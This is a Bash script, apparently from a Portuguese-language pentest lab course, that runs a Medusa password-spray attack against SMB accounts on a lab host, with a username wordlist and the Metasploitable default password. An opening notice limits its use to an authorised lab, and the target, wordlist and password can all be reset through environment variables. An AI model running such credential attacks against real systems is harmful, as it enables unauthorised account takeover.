#!/usr/bin/env bash
set -euo pipefail

# ------------------------------------------------------------------------------
# AVISO ÉTICO E LEGAL
# Este script é destinado exclusivamente a uso educacional em ambiente isolado,
# próprio e autorizado (laboratório de testes). É proibido executar contra
# sistemas de terceiros sem autorização formal e por escrito. O autor deste
# repositório não executou ataques na criação deste material; os resultados
# devem ser obtidos pelo aluno apenas em seu próprio laboratório.
# ------------------------------------------------------------------------------

SCRIPT_DIR="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
ROOT_DIR="$(dirname -- "$SCRIPT_DIR")"

ALVO="${ALVO:-192.168.56.101}"
WL_USERS="${WL_USERS:-$ROOT_DIR/wordlists/usuarios_smb.txt}"
SENHA_SPRAY="${SENHA_SPRAY:-msfadmin}"

[[ -r "$WL_USERS" ]] || { printf 'Erro: wordlist de usuários não encontrada ou ilegível: %s\n' "$WL_USERS" >&2; exit 1; }

printf 'Comando a ser executado:\n'
printf 'medusa -h %q -U %q -p %q -M smbnt -m GROUP:LOCAL -L -t 5 -F\n\n' "$ALVO" "$WL_USERS" "$SENHA_SPRAY"

set +e
medusa -h "$ALVO" -U "$WL_USERS" -p "$SENHA_SPRAY" -M smbnt -m GROUP:LOCAL -L -t 5 -F
rc=$?
set -e

if [[ "$rc" -eq 0 ]]; then
  printf 'Medusa finalizado: credencial encontrada (veja a saída acima).\n'
else
  printf 'Medusa finalizado com código %d. Isso pode indicar que nenhuma credencial foi encontrada ou que ocorreu um erro de execução/rede. Verifique a saída acima.\n' "$rc" >&2
fi

exit "$rc"
